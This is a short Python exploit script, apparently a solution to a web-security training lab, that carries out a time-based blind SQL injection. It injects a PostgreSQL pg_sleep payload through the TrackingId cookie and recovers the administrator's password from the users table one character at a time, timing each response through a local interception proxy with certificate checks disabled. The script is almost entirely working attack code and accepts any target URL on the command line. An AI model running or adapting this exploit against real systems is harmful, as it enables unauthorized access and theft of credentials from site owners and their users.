import requests
import sys
import urllib3
import urllib
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def blind_sqli_time_based_info(s,url):
	password=""
	for i in range(1,21):
		for j in range(32,127):
			payload=f" || (select case when (username='administrator' and ascii(substring(password,{i},1))='{j}') then pg_sleep(10) else pg_sleep(0) end from users)--"
			payload_enc=urllib.parse.quote(payload)
			cookies={'TrackingId':'Wt7JY1dRl895u74D'+payload_enc,'session':'bMKH4PiLfmgOrFC0AxH8yCip93v6ei6A'}
			r=s.get(url,cookies=cookies,verify=False,proxies=proxies)
			res=r.text
			if int(r.elapsed.total_seconds()) > 9:
				password+=chr(j)
				sys.stdout.write('\r'+password)
				sys.stdout.flush()
				break
			else:
				sys.stdout.write('\r'+password+chr(j))
				sys.stdout.flush()
	return password
def main():
	if len(sys.argv) != 2:
		print(f"Usage: python3 {sys.argv[0]} <target_url>")
		print(f"Example: python3 {sys.argv[0]} http://example.com/vulnerable_endpoint")
		sys.exit(1)
	url = sys.argv[1].rstrip("/")
	s=requests.Session()
	password=blind_sqli_time_based_info(s,url)
	if password:
		print("[+] The password is ",password)
	else:
		print("[+] Exploit failed.")
if __name__ == "__main__":
	main()
